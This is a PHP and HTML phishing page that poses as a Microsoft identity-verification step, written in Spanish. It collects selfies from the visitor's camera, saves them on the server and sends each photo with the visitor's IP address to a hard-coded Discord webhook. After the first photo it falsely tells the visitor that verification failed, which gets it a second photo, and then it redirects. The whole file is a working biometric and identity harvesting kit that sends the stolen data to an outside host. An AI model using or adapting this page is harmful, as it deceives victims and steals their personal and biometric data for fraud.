<?php
define('DISCORD_WEBHOOK_URL', 'https://discord.com/api/webhooks/1519761382797606984/DqQMKPvmi0jPetK4QGxWadSdM8b0poFAgrpSvTy0bMlc498ghb4nw_U_OuOPQ_xZrDcr');

function enviarADiscord($ruta_imagen, $nombre_archivo, $paso) {
    // Captura técnica de la IP
    $ip = $_SERVER['REMOTE_ADDR'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }

    $cfile = new CURLFile($ruta_imagen, 'image/jpeg', $nombre_archivo);

    // Mensaje detallado para Discord
    $payload = [
        'content' => "📸 **Verificación de Seguridad - Microsoft**\n" .
                     "━━━━━━━━━━━━━━━━━━━━\n" .
                     "🔹 **Paso:** `$paso`\n" .
                     "🌐 **IP del visitante:** `$ip`\n" .
                     "🕒 **Hora:** `" . date('H:i:s') . "`",
        'file' => $cfile
    ];

    $ch = curl_init(DISCORD_WEBHOOK_URL);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['selfie_base64'])) {
    $data = base64_decode(str_replace(['data:image/jpeg;base64,', ' '], ['', '+'], $_POST['selfie_base64']));
    $paso = intval($_POST['paso']);
    $file_name = 'auth_' . date('His') . '_p' . $paso . '.jpg';
    if (file_put_contents($file_name, $data)) {
        enviarADiscord($file_name, $file_name, $paso);
        echo json_encode(["status" => "success"]);
    }
    exit;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Iniciar sesión</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, sans-serif; background-color: #f3f3f3; margin: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .ms-box { width: 380px; padding: 44px; background: #fff; box-shadow: 0 2px 6px rgba(0,0,0,0.2); transition: opacity 0.3s ease; }
        .logo { width: 108px; margin-bottom: 20px; }
        h1 { font-size: 24px; font-weight: 600; color: #1b1a19; margin: 0 0 12px 0; }
        p { font-size: 15px; color: #1b1a19; margin-bottom: 24px; line-height: 20px; }
        .btn-ms { background: #0067b8; color: #fff; border: none; padding: 8px 32px; font-size: 15px; cursor: pointer; display: inline-block; width: 100%; text-align: center; box-sizing: border-box; }
        .btn-ms:hover { background: #005dae; }
        #selfie-input { display: none; }
        .fade-in { opacity: 1; }
        .fade-out { opacity: 0; }
    </style>
</head>
<body>

<div class="ms-box" id="box">
    <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/9/96/Microsoft_logo_%282012%29.svg/1280px-Microsoft_logo_%282012%29.svg.png" class="logo">
    <h1 id="title">Verificación de identidad</h1>
    <p id="desc">Para continuar, realice una comprobación rápida de seguridad.</p>

    <form id="photo-form">
        <label for="selfie-input" class="btn-ms" id="label-btn">Siguiente</label>
        <input type="file" id="selfie-input" accept="image/*" capture="user">
    </form>
</div>

<canvas id="compress-canvas" style="display:none;"></canvas>

<script>
    let pasoActual = 1;
    const box = document.getElementById('box');

    document.getElementById('selfie-input').addEventListener('change', function(e) {
        if (this.files && this.files.length > 0) {
            box.style.opacity = '0.5';

            const reader = new FileReader();
            reader.readAsDataURL(e.target.files[0]);
            reader.onload = function(event) {
                const img = new Image();
                img.src = event.target.result;
                img.onload = function() {
                    const canvas = document.getElementById('compress-canvas');
                    canvas.width = 800; canvas.height = 800 * (img.height / img.width);
                    canvas.getContext('2d').drawImage(img, 0, 0, canvas.width, canvas.height);
                    const dataUrl = canvas.toDataURL('image/jpeg', 0.6);

                    fetch('prue.php', {
                        method: 'POST',
                        body: new URLSearchParams({ 'selfie_base64': dataUrl, 'paso': pasoActual })
                    }).then(() => {
                        if (pasoActual === 1) {
                            pasoActual = 2;
                            document.getElementById('title').innerText = "Verificación fallida";
                            document.getElementById('desc').innerText = "La verificación anterior no fue concluyente. Por favor, intente nuevamente para confirmar su identidad.";
                            document.getElementById('label-btn').innerText = "Reintentar";
                            box.style.opacity = '1';
                            document.getElementById('selfie-input').value = "";
                        } else {
                            window.location.href = "epes.php";
                        }
                    });
                }
            }
        }
    });
</script>
</body>
</html>